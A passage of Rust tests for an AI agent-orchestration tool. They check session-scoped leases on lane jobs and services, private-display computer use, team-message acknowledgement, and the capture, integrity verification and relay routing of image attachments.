        AgentToolDispatcher::new(
            SessionGoalTools::disconnected(),
            SessionTodoTools::disconnected(),
            Some(coordinator.clone()),
            crate::LspService::new(directory.path()),
            CodingProvider::Codex,
            actor,
            true,
            None,
            None,
            directory.path().to_path_buf(),
            None,
            None,
            None,
            Vec::new(),
            None,
            crate::native_process::ProcessManager::default(),
            PermissionMode::FullAccess,
        )
        .with_lane_tools(lanes.clone())
    };
    let child = dispatcher_for(Uuid::new_v4());
    for name in ["lane_job", "lane_service"] {
        assert!(child.specs().iter().any(|spec| spec["name"] == name));
    }
    let error = child
        .call(
            "lane_service",
            json!({"op": "read", "id": "editor", "path": "/capture"}),
        )
        .await
        .unwrap_err();
    assert!(error.to_string().contains("read needs a lease"), "{error}");
    let error = child
        .call(
            "lane_service",
            json!({"op": "lease", "id": "editor", "owner": root.to_string()}),
        )
        .await
        .unwrap_err();
    assert!(error.to_string().contains("cannot be supplied"), "{error}");
    // Another session's exclusive waits on the parent's lease: the child
    // sees that wait, but never the parent's participant or session id.
    crate::lane_tools::tests::plant_foreign_wait(
        &lanes.root,
        &crate::lane_tools::tests::caller(5),
        &parent_identity,
    );
    let status = child
        .call("lane_service", json!({"op": "status", "id": "editor"}))
        .await
        .unwrap();
    assert_eq!(status["clients"][0]["yours"], false);
    let shown = status.to_string();
    assert!(shown.contains("holder another agent "), "{shown}");
    assert!(!shown.contains(&root.to_string()), "{shown}");

    // The parent's own session passes the lease check (the read then fails
    // only because no service is listening in this fixture).
    let parent = dispatcher_for(root);
    let status = parent
        .call("lane_service", json!({"op": "status", "id": "editor"}))
        .await
        .unwrap();
    assert_eq!(status["clients"][0]["yours"], true);
    assert!(
        status["reason"]
            .as_str()
            .unwrap()
            .contains("holder you until"),
        "{status}"
    );
    let error = parent
        .call(
            "lane_service",
            json!({"op": "read", "id": "editor", "path": "/capture"}),
        )
        .await
        .unwrap_err();
    assert!(!error.to_string().contains("needs a lease"), "{error}");
}

/// Failure mode: the model-facing lane path not running a registered job
/// end to end, or leaking one session's job to another.
#[tokio::test]
#[cfg(target_os = "linux")]
#[ignore = "requires BORG_LANE_EXECUTABLE (a built borg) and a systemd user session"]
async fn lane_jobs_run_from_registered_templates_as_the_calling_session() {
    use crate::lane_tools::tests::{fixture_tools, register_template, spec};
    let executable = std::env::var_os("BORG_LANE_EXECUTABLE").map(std::path::PathBuf::from);
    let (_lanes_dir, lanes, project) = fixture_tools();
    let lanes = crate::lane_tools::LaneTools::new(lanes.root, lanes.templates, executable);
    let mut job = spec(&project, borg_lanes::lanes::Access::Shared { slots: 1 });
    job.argv
        .extend(["-c".into(), "echo built by a lane".into()]);
    register_template(&lanes.templates, "build", job);
    let dispatcher_for = |actor| {
        AgentToolDispatcher::new(
            SessionGoalTools::disconnected(),
            SessionTodoTools::disconnected(),
            None,
            crate::LspService::new(&project),
            CodingProvider::Codex,
            actor,
            false,
            None,
            None,
            project.clone(),
            None,
            None,
            None,
            Vec::new(),
            None,
            crate::native_process::ProcessManager::default(),
            PermissionMode::FullAccess,
        )
        .with_lane_tools(lanes.clone())
    };
    let session = dispatcher_for(Uuid::new_v4());
    let submitted = session
        .call(
            "lane_job",
            json!({"op": "submit", "adapter": "native", "template": "build"}),
        )
        .await
        .unwrap();
    let job_id = submitted["job_id"].as_str().unwrap().to_string();
    let waited = session
        .call(
            "lane_job",
            json!({"op": "wait", "job_id": job_id, "timeout_seconds": 60}),
        )
        .await
        .unwrap();
    assert_eq!(
        waited["state"],
        json!({"Finished": {"exit_code": 0}}),
        "{waited}"
    );
    let log = std::fs::read_to_string(waited["log_path"].as_str().unwrap()).unwrap();
    assert!(log.contains("built by a lane"), "{log}");
    let listed = session
        .call("lane_job", json!({"op": "list"}))
        .await
        .unwrap();
    assert_eq!(listed["jobs"][0]["job_id"], json!(job_id));
    let other = dispatcher_for(Uuid::new_v4());
    let error = other
        .call("lane_job", json!({"op": "status", "job_id": job_id}))
        .await
        .unwrap_err();
    assert!(
        error.to_string().contains("not one of your session's jobs"),
        "{error}"
    );

    // watch=true hands completion to the session's watchers: no polling.
    let watcher_session = Uuid::new_v4();
    let (events, mut received) = tokio::sync::mpsc::channel(8);
    let watched = dispatcher_for(watcher_session).with_watches(crate::watch::Watches::new(
        crate::native_process::ProcessManager::default(),
        events,
        watcher_session,
    ));
    let submitted = watched
        .call(
            "lane_job",
            json!({"op": "submit", "adapter": "native", "template": "build", "watch": true}),
        )
        .await
        .unwrap();
    assert!(submitted["watch"]["watch_id"].is_string(), "{submitted}");
    let event = tokio::time::timeout(std::time::Duration::from_secs(60), received.recv())
        .await
        .expect("the lane watcher reports the job's exit")
        .unwrap();
    assert!(event.contains("lane job"), "{event}");
    assert!(event.contains("Finished"), "{event}");
}

/// Backend for the live lane-service test below: this test binary re-executed
/// as a minimal HTTP server; `/` reports its pid, other paths answer `ok`.
#[test]
#[cfg(target_os = "linux")]
#[ignore = "fake HTTP backend; launched by lane_service_leases_belong_to_the_calling_session_live"]
fn fake_http_backend() {
    use std::io::{BufRead, Write};
    if std::env::var_os("BORG_TEST_FAKE_HTTP_BACKEND").is_none() {
        return;
    }
    let port: u16 = std::env::args().next_back().unwrap().parse().unwrap();
    let listener = std::net::TcpListener::bind(("127.0.0.1", port)).unwrap();
    for mut stream in listener.incoming().flatten() {
        std::thread::spawn(move || {
            let mut reader = std::io::BufReader::new(stream.try_clone().unwrap());
            let mut request = String::new();
            let _ = reader.read_line(&mut request);
            let mut header = String::new();
            while reader.read_line(&mut header).is_ok_and(|read| read > 2) {
                header.clear();
            }
            let body = if request.split_whitespace().nth(1) == Some("/") {
                format!("pid={}\n", std::process::id())
            } else {
                "ok\n".to_string()
            };
            let _ = write!(
                stream,
                "HTTP/1.0 200 OK\r\ncontent-length: {}\r\n\r\n{body}",
                body.len()
            );
        });
    }
}

/// Failure mode: a real supervised service accepting one session's lease,
/// restart or capture read on behalf of another.
#[tokio::test]
#[cfg(target_os = "linux")]
#[ignore = "requires BORG_LANE_EXECUTABLE (a built borg)"]
async fn lane_service_leases_belong_to_the_calling_session_live() {
    use crate::lane_tools::tests::fixture_tools;
    let executable = std::path::PathBuf::from(std::env::var_os("BORG_LANE_EXECUTABLE").unwrap());
    let backend = std::env::current_exe().unwrap();
    let (_lanes_dir, lanes, project) = fixture_tools();
    let lanes =
        crate::lane_tools::LaneTools::new(lanes.root, lanes.templates, Some(executable.clone()));
    let ports: Vec<u16> = (0..3)
        .map(|_| {
            std::net::TcpListener::bind("127.0.0.1:0")
                .unwrap()
                .local_addr()
                .unwrap()
                .port()
        })
        .collect();
    let cli = |args: &[&str]| {
        let output = std::process::Command::new(&executable)
            .args(["lane", "--state-dir"])
            .arg(&lanes.root)
            .arg("--json")
            .args(args)
            .env("BORG_LANE_SCOPE", "0")
            .env("BORG_LANE_DEGRADED", "1")
            .env("BORG_LANE_EXECUTABLE", &executable)
            .output()
            .unwrap();
        assert!(
            output.status.success(),
            "{args:?}: {}",
            String::from_utf8_lossy(&output.stderr)
        );
    };
    let resource = format!("bridge-editor-{}", Uuid::new_v4().simple());
    cli(&[
        "resource",
        "set-capacity",
        "--name",
        &resource,
        "--slots",
        "1",
    ]);
    let spec = json!({
        "id": "editor",
        "argv": [backend, "--exact", "subagents::tests::fake_http_backend",
                 "--include-ignored", "--quiet", "{port}"],
        "cwd": project, "env": [["BORG_TEST_FAKE_HTTP_BACKEND", "1"]],
        "resources": [{"key": {"scope": "Host", "name": resource}, "access": {"Shared": {"slots": 1}}}],
        "adapter_enforces_leases": false, "read_only_paths": ["/", "/health"],
        "memory_max_bytes": 134217728,
        "admission": {"min_available_ram_bytes": 0, "reserve_ram_bytes": 0,
                      "min_free_disk_bytes": 0, "reserve_disk_bytes": 0, "disk_path": project},
        "health": {"argv": ["/health"], "kind": "http", "interval_ms": 100, "timeout_ms": 1000},
        "restart": {"max_restarts": 3, "backoff_ms": 100, "debounce_ms": 100},
        "endpoint": {"listen": format!("127.0.0.1:{}", ports[0]), "backend_ports": [ports[1], ports[2]]},
        "restore": null
    });
    let definition = project.join("service.json");
    std::fs::write(&definition, spec.to_string()).unwrap();
    cli(&[
        "service",
        "start",
        "editor",
        "--definition",
        definition.to_str().unwrap(),
    ]);

    let dispatcher_for = |actor| {
        AgentToolDispatcher::new(
            SessionGoalTools::disconnected(),
            SessionTodoTools::disconnected(),
            None,
            crate::LspService::new(&project),
            CodingProvider::Codex,
            actor,
            false,
            None,
            None,
            project.clone(),
            None,
            None,
            None,
            Vec::new(),
            None,
            crate::native_process::ProcessManager::default(),
            PermissionMode::FullAccess,
        )
        .with_lane_tools(lanes.clone())
    };
    let (a, b) = (
        dispatcher_for(Uuid::new_v4()),
        dispatcher_for(Uuid::new_v4()),
    );
    let service = |args: Value| {
        json!({"id": "editor"})
            .as_object()
            .unwrap()
            .clone()
            .into_iter()
            .chain(args.as_object().unwrap().clone())
            .collect::<serde_json::Map<String, Value>>()
    };
    let leased = a
        .call(
            "lane_service",
            Value::Object(service(json!({"op": "lease", "purpose": "capture"}))),
        )
        .await
        .unwrap();
    assert_eq!(leased["clients"][0]["yours"], true, "{leased}");
    let refused = b
        .call(
            "lane_service",
            Value::Object(service(json!({"op": "lease"}))),
        )
        .await
        .unwrap_err();
    assert!(
        format!("{refused:#}").contains("another owner"),
        "{refused:#}"
    );
    let refused = b
        .call(
            "lane_service",
            Value::Object(service(json!({"op": "read", "path": "/"}))),
        )
        .await
        .unwrap_err();
    assert!(refused.to_string().contains("needs a lease"), "{refused}");
    let read = a
        .call(
            "lane_service",
            Value::Object(service(json!({"op": "read", "path": "/"}))),
        )
        .await
        .unwrap();
    assert_eq!(read["status"], 200, "{read}");
    assert!(read["body"].as_str().unwrap().starts_with("pid="), "{read}");
    let released = a
        .call(
            "lane_service",
            Value::Object(service(json!({"op": "release"}))),
        )
        .await
        .unwrap();
    assert_eq!(released["clients"], json!([]), "{released}");
    let leased = b
        .call(
            "lane_service",
            Value::Object(service(json!({"op": "lease"}))),
        )
        .await
        .unwrap();
    assert_eq!(leased["clients"][0]["yours"], true, "{leased}");
    b.call(
        "lane_service",
        Value::Object(service(json!({"op": "release"}))),
    )
    .await
    .unwrap();
    cli(&["service", "stop", "editor"]);
}

/// Failure mode: private-display input or lifetime leaking onto the user's
/// machine -- an app driven through the uinput seat, or an app and its
/// compositor outliving the session that launched them.
#[tokio::test]
#[cfg(target_os = "linux")]
#[ignore = "requires a GPU render node, borg-display (BORG_DISPLAY_BIN or PATH), AT-SPI2 and vkcube"]
async fn computer_use_live_private_display() {
    let directory = tempdir().unwrap();
    let session_id = Uuid::new_v4();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        session_id,
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );
    let call = |arguments: Value| dispatcher.call("computer_use", arguments);
    let launched = call(
        json!({"op": "launch", "argv": ["vkcube", "--wsi", "wayland"],
        "width": 800, "height": 600}),
    )
    .await
    .unwrap();
    assert_eq!(launched["display"]["gpu_accelerated"], true, "{launched}");
    let pid = launched["pid"].as_i64().unwrap() as i32;
    let window_id = launched["windows"][0]["id"].as_str().unwrap().to_string();
    assert!(window_id.starts_with("pd:"), "{launched}");
    let clicked = call(json!({"op": "pointer_click", "window_id": window_id, "x": 400, "y": 300}))
        .await
        .unwrap();
    assert_eq!(clicked["dispatched"], true);
    let shot = call(json!({"op": "screenshot", "scope": "window", "window_id": window_id}))
        .await
        .unwrap();
    assert_eq!(
        (shot["width"].as_u64(), shot["height"].as_u64()),
        (Some(800), Some(600))
    );
    assert_eq!(shot["borg_attachments"][0]["media_type"], "image/png");
    for (runtime, code) in [
        ("python", "cua.list_windows('private')"),
        ("javascript", "await cua.list_windows('private')"),
    ] {
        let listed = dispatcher
            .call("runtime_exec", json!({"runtime": runtime, "code": code}))
            .await
            .unwrap();
        assert_eq!(
            listed["value"]["windows"][0]["id"],
            window_id.as_str(),
            "{listed}"
        );
    }
    let devices = std::fs::read_to_string("/proc/bus/input/devices").unwrap();
    assert!(
        !devices.contains("Borg virtual input"),
        "private input used uinput"
    );
    dispatcher
        .persistent_runtimes
        .stop_session(session_id)
        .await;
    assert_eq!(
        unsafe { libc::kill(pid, 0) },
        -1,
        "launched app survived the session"
    );
}

/// Settling a delivery at the session projection must not turn a worker's own
/// `acknowledge_team_message` into an error.
///
/// The projection now admits a team message as soon as the child journals it
/// as complete, so by the time the worker acknowledges, the delivery is no
/// longer pending. The ack lookup searches only the pending set, so an
/// already-admitted message reports "unread team message not found" -- a
/// worker that did exactly what it was told is told it imagined the message.
#[tokio::test]
async fn acknowledging_an_already_admitted_team_message_is_idempotent() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        3,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let worker = coordinator
        .table
        .lock()
        .await
        .reserve("worker", &launch())
        .unwrap();
    bind_test_team(directory.path(), store.as_ref(), root, &[worker.session_id]).await;

    let workspace_store = coordinator.workspace_store().await.unwrap();
    let binding = store
        .workspace_binding(worker.session_id)
        .await
        .unwrap()
        .unwrap();
    let director = store
        .workspace_binding(root)
        .await
        .unwrap()
        .unwrap()
        .participant_id;
    let receipt = workspace_store
        .append_message(crate::NewWorkspaceMessage {
            workspace_id: binding.workspace_id,
            author_id: director,
            text: "freeze the build".to_string(),
            mentions: Vec::new(),
            attachments: Vec::new(),
            audience: crate::Audience::Direct {
                participant: binding.participant_id,
            },
            mode: crate::DeliveryMode::Boundary,
            thread_id: None,
            reply_to_message_id: None,
            idempotency_key: "test-freeze".to_string(),
        })
        .await
        .unwrap();
    let message_id = receipt.message_id;

    // What the session projection now does once the child journals the
    // prompt as complete.
    workspace_store
        .transition_message_delivery(
            binding.workspace_id,
            message_id,
            binding.participant_id,
            crate::DeliveryState::Admitted,
            None,
        )
        .await
        .unwrap();

    coordinator
        .acknowledge_message_for_session(worker.session_id, message_id)
        .await
        .expect("acknowledging an admitted team message must succeed");
    assert_eq!(
        workspace_store
            .message_deliveries(message_id)
            .await
            .unwrap()
            .into_iter()
            .find(|delivery| delivery.recipient_id == binding.participant_id)
            .unwrap()
            .state,
        crate::DeliveryState::Acknowledged
    );

    // A second ack is a no-op, not a failure.
    coordinator
        .acknowledge_message_for_session(worker.session_id, message_id)
        .await
        .expect("acknowledgement must be idempotent");
    scratch.discard().await;
}

/// Failure mode: the sender wrote `BORG_AGENT_TOOL_PROVIDER` in kebab-case while
/// `borg __agent-mcp` parses snake_case, so the tool server exited at startup and
/// the session silently lost every `mcp__borg_agent__*` tool.
#[tokio::test]
async fn agent_tool_provider_environment_parses_back_for_every_provider() {
    for provider in [
        CodingProvider::Codex,
        CodingProvider::Claude,
        CodingProvider::OpenCode,
        CodingProvider::Kimi,
        CodingProvider::Glm,
        CodingProvider::OpenRouter,
        CodingProvider::OpenAiCompatible,
    ] {
        let directory = tempdir().unwrap();
        let dispatcher = AgentToolDispatcher::new(
            SessionGoalTools::disconnected(),
            SessionTodoTools::disconnected(),
            None,
            crate::LspService::new(directory.path()),
            provider,
            Uuid::new_v4(),
            false,
            None,
            None,
            directory.path().to_path_buf(),
            None,
            None,
            None,
            Vec::new(),
            None,
            crate::native_process::ProcessManager::default(),
            PermissionMode::FullAccess,
        );
        let server = AgentToolServer::start(directory.path(), Uuid::new_v4(), dispatcher)
            .await
            .expect("the agent tool server starts");
        let external = server
            .external_mcp_server()
            .expect("the MCP server description is produced");
        let sent = external
            .env
            .get("BORG_AGENT_TOOL_PROVIDER")
            .expect("the provider is always passed to the tool server")
            .clone();

        let parsed: CodingProvider = serde_json::from_value(serde_json::Value::String(
            sent.clone(),
        ))
        .unwrap_or_else(|error| {
            panic!(
                "{provider:?} sends BORG_AGENT_TOOL_PROVIDER={sent:?}, which \
                         `borg __agent-mcp` rejects: {error}"
            )
        });
        assert_eq!(
            parsed, provider,
            "{sent:?} must round trip back to the provider that sent it"
        );
    }
}

#[tokio::test]
async fn watcher_yield_is_hidden_and_rejected_until_opted_in() {
    let directory = tempdir().unwrap();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        Uuid::new_v4(),
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );
    let args = json!({"watch_ids": [Uuid::new_v4()], "reason": "build is running"});
    let error = dispatcher.call("await_watchers", args).await.unwrap_err();
    assert!(error.to_string().contains("watcher yield is disabled"));
    assert!(
        !dispatcher
            .specs()
            .iter()
            .any(|tool| tool["name"] == "await_watchers")
    );
    assert!(
        dispatcher
            .specs()
            .iter()
            .any(|tool| tool["name"] == "watch")
    );

    let enabled = dispatcher.with_watcher_yield(true);
    let server = AgentToolServer::start(directory.path(), Uuid::new_v4(), enabled)
        .await
        .unwrap();
    let external = server.external_mcp_server().unwrap();
    assert!(
        external
            .allowed_tools
            .iter()
            .any(|name| name == "mcp__borg_agent__await_watchers")
    );
}

#[tokio::test]
async fn antigravity_mcp_surface_uses_code_mode_and_follows_provider_switch() {
    let directory = tempdir().unwrap();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Claude,
        Uuid::new_v4(),
        true,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    )
    .with_watcher_yield(true);
    let server = AgentToolServer::start(directory.path(), Uuid::new_v4(), dispatcher.clone())
        .await
        .unwrap();
    let initial = server.external_mcp_server().unwrap();
    assert_eq!(
        initial
            .env
            .get("BORG_AGENT_TOOL_PROVIDER")
            .map(String::as_str),
        Some("claude")
    );
    dispatcher.configure_command_environment(initial.env.clone());

    dispatcher.set_provider(CodingProvider::Gemini);
    let switched = server.external_mcp_server().unwrap();
    assert_eq!(
        switched
            .env
            .get("BORG_AGENT_TOOL_PROVIDER")
            .map(String::as_str),
        Some("gemini")
    );
    assert_eq!(
        dispatcher
            .environment_for_command()
            .get("BORG_AGENT_TOOL_PROVIDER")
            .map(String::as_str),
        Some("gemini")
    );
    let mut names: Vec<_> = dispatcher
        .subscription_mcp_specs(true)
        .into_iter()
        .filter_map(|spec| spec["name"].as_str().map(str::to_string))
        .collect();
    names.sort();
    assert_eq!(names, vec!["await_watchers", "runtime_exec"]);
    assert_eq!(
        switched.allowed_tools,
        vec![
            "mcp__borg_agent__runtime_exec".to_string(),
            "mcp__borg_agent__await_watchers".to_string(),
        ]
    );
}

/// One-pixel PNG, small but a genuine PNG signature.
fn sample_png() -> Vec<u8> {
    let mut bytes = vec![0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a];
    bytes.extend_from_slice(b"fake IDAT payload for tests");
    bytes
}

/// The whole point of capturing bytes rather than forwarding a path: the
/// message has to still deliver the real image once the sender's file is gone.
/// A path-carrying design passes every test until exactly this moment.
#[tokio::test]
async fn a_forwarded_image_replays_from_captured_bytes_after_the_original_is_deleted() {
    let root = tempdir().expect("journal root");
    let source = root.path().join("evidence.png");
    let original = sample_png();
    std::fs::write(&source, &original).expect("write source image");

    let captured = capture_message_attachments(root.path(), std::slice::from_ref(&source))
        .await
        .expect("capture image");
    assert_eq!(captured.len(), 1);
    assert_eq!(captured[0].media_type, "image/png");
    assert_eq!(captured[0].byte_len, original.len() as u64);
    assert_eq!(captured[0].name, "evidence.png");
    // The durable reference must not smuggle the sender's location.
    let reference = serde_json::to_string(&captured[0]).expect("serialize reference");
    assert!(
        !reference.contains(source.to_str().expect("utf-8 path")),
        "durable reference leaked the sender's path: {reference}"
    );

    std::fs::remove_file(&source).expect("delete the sender's original");

    let resolved = resolve_message_attachments(root.path(), &captured)
        .await
        .expect("replay must not depend on the sender's file");
    assert_eq!(resolved.len(), 1);
    assert_eq!(
        std::fs::read(&resolved[0]).expect("read replayed image"),
        original,
        "replay delivered different bytes than were captured"
    );
}

/// Verification exists so a damaged blob fails loudly instead of being handed
/// to a model as though it were the sender's image.
#[tokio::test]
async fn a_tampered_attachment_fails_verification_instead_of_being_delivered() {
    let root = tempdir().expect("journal root");
    let source = root.path().join("shot.png");
    std::fs::write(&source, sample_png()).expect("write source image");
    let captured = capture_message_attachments(root.path(), &[source])
        .await
        .expect("capture image");

    let blob = attachment_blob_path(root.path(), &captured[0]);
    let mut corrupted = sample_png();
    corrupted.extend_from_slice(b"appended by something else");
    std::fs::write(&blob, corrupted).expect("corrupt the stored blob");

    let error = resolve_message_attachments(root.path(), &captured)
        .await
        .expect_err("a blob that no longer matches its digest must not be delivered");
    let error = format!("{error:#}");
    assert!(
        error.contains("integrity verification") || error.contains("recorded"),
        "unexpected error: {error}"
    );

    // A blob that is simply missing must fail too, rather than silently
    // delivering a message with its images dropped.
    std::fs::remove_file(&blob).expect("remove blob");
    assert!(
        resolve_message_attachments(root.path(), &captured)
            .await
            .is_err(),
        "a missing blob must fail the message, not drop the image"
    );
}

/// A message already in the journal must survive losing one of its blobs:
/// replay drops that image behind a visible placeholder and keeps the rest,
/// rather than failing the inbox read and, with it, the session host.
#[tokio::test]
async fn a_replayed_message_with_a_lost_blob_keeps_its_text_and_other_images() {
    let root = tempdir().expect("journal root");
    let kept = root.path().join("kept.png");
    let lost = root.path().join("lost.png");
    std::fs::write(&kept, sample_png()).expect("write kept image");
    let mut other = sample_png();
    other.extend_from_slice(b"distinct");
    std::fs::write(&lost, &other).expect("write lost image");
    let captured = capture_message_attachments(root.path(), &[kept, lost])
        .await
        .expect("capture images");
    assert_eq!(captured.len(), 2);
    std::fs::remove_file(attachment_blob_path(root.path(), &captured[1]))
        .expect("lose the second blob");

    let (resolved, unavailable) =
        resolve_replayed_message_attachments(root.path(), &captured).await;
    assert_eq!(
        resolved,
        vec![attachment_blob_path(root.path(), &captured[0])]
    );
    assert_eq!(unavailable, vec![captured[1].name.clone()]);
    assert_eq!(
        with_unavailable_image_notes("look at these".to_string(), &unavailable),
        format!("look at these\n[image unavailable: {}]", captured[1].name)
    );
    assert_eq!(
        with_unavailable_image_notes(String::new(), &unavailable),
        format!("[image unavailable: {}]", captured[1].name)
    );
}

/// The capture boundary is what stops a message attachment from becoming a
/// way to read arbitrary files, so it refuses on content rather than on name.
#[tokio::test]
async fn attachment_capture_refuses_non_images_and_oversized_and_overlong_sets() {
    let root = tempdir().expect("journal root");

    // A non-image renamed to look like one is still not an image.
    let disguised = root.path().join("secrets.png");
    std::fs::write(&disguised, b"BORG_TOKEN=supersecret\n").expect("write disguised file");
    let error = format!(
        "{:#}",
        capture_message_attachments(root.path(), &[disguised])
            .await
            .expect_err("a non-image must be refused on content, not trusted by extension")
    );
    assert!(error.contains("PNG or JPEG"), "unexpected error: {error}");

    // A directory is not a regular file.
    let directory = root.path().join("a_directory.png");
    std::fs::create_dir(&directory).expect("create directory");
    assert!(
        capture_message_attachments(root.path(), &[directory])
            .await
            .is_err(),
        "a directory must not be captured as an image"
    );

    // Bytes that only claim to be an image cannot be fitted and are refused.
    let corrupt = root.path().join("corrupt.png");
    let mut garbage = sample_png()[..8].to_vec();
    garbage.resize(MAX_MESSAGE_ATTACHMENT_BYTES as usize + 1, 0);
    std::fs::write(&corrupt, &garbage).expect("write corrupt image");
    assert!(
        capture_message_attachments(root.path(), &[corrupt])
            .await
            .is_err(),
        "an undecodable image must be refused"
    );

    // More attachments than the channel accepts.
    let mut many = Vec::new();
    for index in 0..=MAX_MESSAGE_ATTACHMENTS {
        let path = root.path().join(format!("shot{index}.png"));
        std::fs::write(&path, sample_png()).expect("write image");
        many.push(path);
    }
    assert!(
        capture_message_attachments(root.path(), &many)
            .await
            .is_err(),
        "more than {MAX_MESSAGE_ATTACHMENTS} attachments must be refused"
    );
}

/// A screenshot larger than the delivery budget used to be refused outright.
/// It is delivered instead, fitted, and what is hashed and verified is the
/// fitted image the recipient actually receives.
#[tokio::test]
async fn an_oversized_screenshot_is_fitted_and_delivered_verified() {
    let root = tempdir().expect("journal root");
    // Smooth structure plus mild noise: a large PNG that JPEG compresses well,
    // like a real screenshot.
    let noise = image::RgbImage::from_fn(2560, 1440, |x, y| {
        let h = x.wrapping_mul(2654435761) ^ y.wrapping_mul(40503).rotate_left(13);
        let jitter = |shift: u32| ((h >> shift) & 31) as u8;
        image::Rgb([
            (x / 11) as u8 / 2 + jitter(3),
            (y / 6) as u8 / 2 + jitter(11),
            ((x + y) / 17) as u8 / 2 + jitter(19),
        ])
    });
    let source = root.path().join("screenshot.png");
    noise.save(&source).expect("write screenshot");
    assert!(std::fs::metadata(&source).unwrap().len() > MAX_MESSAGE_ATTACHMENT_BYTES);

    let captured = capture_message_attachments(root.path(), &[source])
        .await
        .expect("an oversized screenshot is fitted, not refused");
    assert_eq!(captured.len(), 1);
    assert!(captured[0].byte_len <= MAX_MESSAGE_ATTACHMENT_BYTES);
    assert_eq!(captured[0].media_type, "image/jpeg");
    assert_eq!(captured[0].name, "screenshot.jpg");

    let bytes = load_message_attachment(root.path(), &captured[0])
        .await
        .expect("the fitted blob verifies against its own digest");
    let delivered = image::load_from_memory(&bytes).expect("delivered bytes decode");
    assert_eq!((delivered.width(), delivered.height()), (2560, 1440));
}

/// Journals written before image forwarding must keep replaying. A body that
/// fails to deserialize would strand every earlier message in the workspace.
#[test]
fn a_message_body_written_before_image_forwarding_still_replays() {
    let body: crate::WorkspaceMessageBody =
        serde_json::from_str(r#"{"text":"older message","mentions":[]}"#)
            .expect("bodies written before attachments must still deserialize");
    assert_eq!(body.text, "older message");
    assert!(body.attachments.is_empty());
}

/// Build two rooted sessions sharing one workspace, plus a coordinator.
async fn image_routing_fixture(
    directory: &std::path::Path,
) -> (
    SubagentCoordinator,
    Uuid,
    Uuid,
    Arc<crate::session_store::postgres::PostgresSessionStore>,
    crate::session_store::postgres::testing::ScratchDatabase,
) {
    let sender = Uuid::new_v4();
    let recipient = Uuid::new_v4();
    let workspace_id = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    for session in [sender, recipient] {
        store
            .create_session_in_workspace(session, workspace_id)
            .await
            .unwrap();
    }
    let workspace = store.workspace_store().await.unwrap().unwrap();
    let human = crate::local_human_participant_id("Human");
    for (session, label) in [(sender, "Sender root"), (recipient, "Recipient root")] {
        workspace
            .ensure_execution_workspace(
                workspace_id,
                "shared project",
                human,
                "Human",
                session,
                label,
            )
            .await
            .unwrap();
    }
    // Both sessions record the SAME host. That is one of the three things the
    // attachment preflight accepts as proof of a shared blob store; without
    // it these sessions are merely two rows that nothing places on this
    // machine.
    let host_id = Uuid::new_v4();
    for session in [sender, recipient] {
        let binding = store.workspace_binding(session).await.unwrap().unwrap();
        store
            .attach_workspace(crate::SessionWorkspaceBinding {
                host_id: Some(host_id),
                ..binding
            })
            .await
            .unwrap();
    }
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory,
        sender,
        launch(),
        1,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    (coordinator, sender, recipient, store, scratch)
}

/// A participant with no session in this installation is reached only
/// through this host's relay, so its images can travel only when the sender is
/// enrolled. Unenrolled, the refusal has to land before the first durable
/// write: this route creates a direct workspace and appends a message, and a
/// message admitted without its pictures is the fake delivery this path exists
/// to prevent. Enrolled, the durable message must carry the image references,
/// because they are all the relay outbox has to upload from.
///
/// The guard must sit AFTER the local-session redirect, though. Participant
/// addressing is the normal way to reach a known peer, and refusing every
/// attachment on sight made same-host forwarding work only through
/// session:<UUID> syntax -- see the sibling test.
#[tokio::test]
async fn images_to_a_participant_with_no_local_session_need_an_enrolled_relay() {
    let directory = tempdir().unwrap();
    let (coordinator, sender, _recipient, store, scratch) =
        image_routing_fixture(directory.path()).await;
    // Discovered elsewhere: a real participant that was discovered, holding a
    // workspace of its own so it stays off this sender's roster, and with no
    // session here so the local redirect cannot fire. That is what "no local
    // session" means in production. A participant that simply does not exist
    // fails the direct-workspace path for an unrelated reason, which would
    // leave the refusal below untested.
    let elsewhere = Uuid::new_v4();
    store
        .workspace_store()
        .await
        .unwrap()
        .unwrap()
        .ensure_execution_workspace(
            Uuid::new_v4(),
            "elsewhere project",
            crate::local_human_participant_id("Human"),
            "Human",
            elsewhere,
            "Elsewhere root",
        )
        .await
        .unwrap();

    let source = directory.path().join("screenshot.png");
    std::fs::write(&source, sample_png()).unwrap();
    let attachments = capture_message_attachments(directory.path(), &[source])
        .await
        .unwrap();
    let options = TeamMessageOptions {
        attachments: attachments.clone(),
        ..TeamMessageOptions::default()
    };
    let enrolled = store.workspace_binding(sender).await.unwrap().unwrap();
    store
        .attach_workspace(crate::SessionWorkspaceBinding {
            host_id: None,
            ..enrolled.clone()
        })
        .await
        .unwrap();
    let workspaces = store.workspace_store().await.unwrap().unwrap();
    let workspaces_before = workspaces
        .list_workspaces_for_participant(enrolled.participant_id)
        .await
        .unwrap()
        .len();

    let refusal = coordinator
        .route_workspace_participant_message_as(
            sender,
            elsewhere,
            "here is the failing frame",
            options.clone(),
            DeliveryMode::NextTurn,
        )
        .await;
